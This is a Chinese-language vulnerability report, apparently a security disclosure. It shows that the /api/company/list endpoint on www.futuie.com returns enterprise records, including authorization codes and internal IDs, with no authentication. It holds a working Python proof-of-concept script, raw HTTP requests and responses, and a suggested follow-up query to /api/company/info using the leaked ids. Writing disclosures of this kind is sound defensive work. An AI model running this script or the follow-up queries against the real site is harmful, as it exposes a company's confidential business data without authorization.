# futuie company_biz /api/company/list 未授权读取企业客户清单

## 1. 前置条件
- 无需账号、Cookie、Token、登录态。
- 目标主机：`www.futuie.com`（企业试用申请网关 company_biz）。
- 必需请求头：`futuie-extend: prod`（网关路由要求）；建议同时带浏览器 UA、`Referer: https://www.futuie.com/zh-cn/`、`Origin: https://www.futuie.com`。
- 无签名、无时间戳、无 nonce 校验。

## 2. 复现脚本

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
futuie company_biz /api/company/list 未授权读取企业清单
用法: python futuie_company_list_unauth.py [https://www.futuie.com]
只读探测；不要对 /info、/apply、写类接口做批量遍历。
"""
import json
import sys

import requests
import urllib3

urllib3.disable_warnings()

BASE = (sys.argv[1] if len(sys.argv) > 1 else "https://www.futuie.com").rstrip("/")

COMMON = {
    "type": "company",
    "serviceid": "1074192",
    "methodid": "11",
    "phone_region": "+1",
    "phone_number": "6505550123",   # 占位号码，仅用于满足网关参数
}

HEADERS = {
    "User-Agent": ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
                   "AppleWebKit/537.36 (KHTML, like Gecko) "
                   "Chrome/130.0.0.0 Safari/537.36"),
    "futuie-extend": "prod",
    "Accept": "application/json, text/plain, */*",
    "Referer": BASE + "/zh-cn/",
    "Origin": BASE,
}


def main():
    s = requests.Session()
    s.trust_env = False          # 关键：避免本机代理污染会话
    s.verify = False

    # ---- step 1: 匿名读企业清单 ----
    r = s.get(BASE + "/api/company/list", params=COMMON,
              headers=HEADERS, timeout=30)
    print("[*] GET /api/company/list -> %s, %s bytes"
          % (r.status_code, len(r.content)))
    print("[*] content-type:", r.headers.get("Content-Type"))
    try:
        j = r.json()
    except Exception:
        print("[-] 非 JSON，前 300 字节:", r.text[:300])
        return

    print("[*] code=%r message=%r" % (j.get("code"), j.get("message")))
    rows = (j.get("data") or {}).get("list") or []
    print("[*] list 条数: %d" % len(rows))
    if rows:
        sample = rows[0]
        print("[*] 首条字段:", sorted(sample.keys()))
        # 打印少量关键字段（脱敏输出）
        redacted = dict(sample)
        for k in ("auth_code", "platform_auth_code", "name"):
            if k in redacted:
                redacted[k] = "<REDACTED>"
        print("[*] 首条样例:", json.dumps(redacted, ensure_ascii=False)[:800])

    # ---- step 2: 阴性对照，排除网关兜底 200 ----
    r2 = s.get(BASE + "/api/company/trial/notexist", params={
        "type": "company", "serviceid": "1074192", "methodid": "11"},
        headers={"futuie-extend": "prod",
                 "User-Agent": HEADERS["User-Agent"]},
        timeout=30)
    print("[*] 阴性对照 /api/company/trial/notexist -> %s" % r2.status_code)
    print("[*] 对照 body:", r2.text[:200])

    # ---- 判定 ----
    ok = (r.status_code == 200
          and isinstance(j, dict)
          and j.get("code") == 0
          and isinstance(rows, list) and len(rows) > 0
          and r2.status_code == 200
          and '"code":500' in r2.text.replace(" ", ""))
    print("[%s] 未授权读取成立" % ("VULN" if ok else "NO-VULN"))

    if ok:
        print("[*] 泄露字段含: auth_code/platform_auth_code(ESOP 授权码), "
              "platform_id, inner_code, stock_code, market_type, "
              "is_audited, set_flag, is_gray_protected")
        print("[*] 清单不含 phone/email —— 本条只证明企业侧业务数据泄露")
        print("[*] 后续: /api/company/info 已注册且仅缺 company_id"
              "（body 解码接口，需按 POST/JSON 试），"
              "可用上面某条的 id 作为对象键，单条只读即可，不要遍历。")


if __name__ == "__main__":
    main()
```

## 3. 原始请求 / 响应

```http
GET /api/company/list?type=company&serviceid=1074192&methodid=11&phone_region=%2B1&phone_number=6505550123 HTTP/1.1
Host: www.futuie.com
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36
futuie-extend: prod
Accept: application/json, text/plain, */*
Referer: https://www.futuie.com/zh-cn/
Origin: https://www.futuie.com
```

```http
HTTP/1.1 200 OK
Content-Length: 133660

{"code":0,"message":"成功","data":{"list":[{
  "allow_exercise":"Y",
  "auth_code":"<REDACTED>",
  "be_delisted":"N",
  "create_time":"<DATE>",
  "id":120002,
  "inner_code":"1222",
  "is_audited":false,
  "market_type":"HK",
  "market_type_text":"港股",
  "open_dyc":"Y","open_rsu":"N","open_option":"Y",
  "platform_auth_code":"<REDACTED>",
  "platform_id":120001,
  "stock_code":"00700",
  "name":"<COMPANY_NAME>",
  "be_listed":"Y",
  "category":"REAL",
  "set_flag":"0",
  "is_gray_protected":"N"
}, ...]}}
```

阴性对照（未注册路径，用于排除 WAF/网关伪造 200）：

```http
GET /api/company/trial/notexist?type=company&serviceid=1074192&methodid=11 HTTP/1.1
Host: www.futuie.com
futuie-extend: prod
```

```http
HTTP/1.1 200
{"code":500,"message":"服务器有点忙","data":[]}
```

相邻接口探路（只读、不带 body）：

```http
GET /api/company/info?type=company&serviceid=1074192&methodid=11&phone_region=%2B1&phone_number=6505550123 HTTP/1.1
Host: www.futuie.com
futuie-extend: prod
```

```http
HTTP/1.1 200
{"code":-21101,"message":"failed to decode request body: proto: required field company_biz.InfoReq.company_id not set","data":[]}
```

→ 说明 `/api/company/info` 是已注册路由、参数走 body 解码，`company_id` 是必填对象键，可用清单里的 `id` 继续读单条企业详情（本次仅到探路，未继续）。

## 4. 判据 / 排除误报
- **成立**：HTTP 200 + `code==0` + `message=="成功"` + `data.list` 非空且含 `auth_code`/`platform_auth_code`/`platform_id`/`inner_code` 等仅内部可见字段 + 响应体量正常（实测 133,660 字节）。
- **必须做阴性对照**：未注册的 `/api/company/*/notexist` 返回统一 `{"code":500,"message":"服务器有点忙"}`。若对照也返回 `code=0` 或返回 SPA 首页，说明命中的是网关兜底/前端回落，不可判定为未授权。
- **前端佐证**：www.futuie.com 的 Nuxt bundle 只引用 `/company/trial/{info,info-check,apply-trial}`，从未引用 `/company/list`，说明该接口不是公网站点公开数据源。
- 清单不含 `phone`/`email`：不要把它当成用户 PII 泄露上报，按「企业侧敏感业务数据（授权码/平台 ID/内部编码）」定性。

## 5. 失败时的常见原因
| 现象 | 原因 |
|---|---|
| 401/403 或 `code!=0` | 目标已补鉴权 / 网关策略变更 |
| 网关层直接拒绝（非 JSON） | 漏了 `futuie-extend: prod`，或 UA/Referer/Origin 不匹配 |
| 返回 SPA HTML | 代理/VPN 重定向到前端，用 `trust_env=False` 直连复核 |
| 对照也 200+code=0 | 命中的是兜底路由，不是真实业务接口，结论作废 |
| `/info` 报 `required field ... not set` | 走错方法：该接口从 body 解码 proto，应 POST/JSON 传 `company_id` |

## 6. 边界
只读，未做任何写操作；未遍历 `/info` 或 `apply-trial`。授权码等业务敏感值在本条目中已脱敏。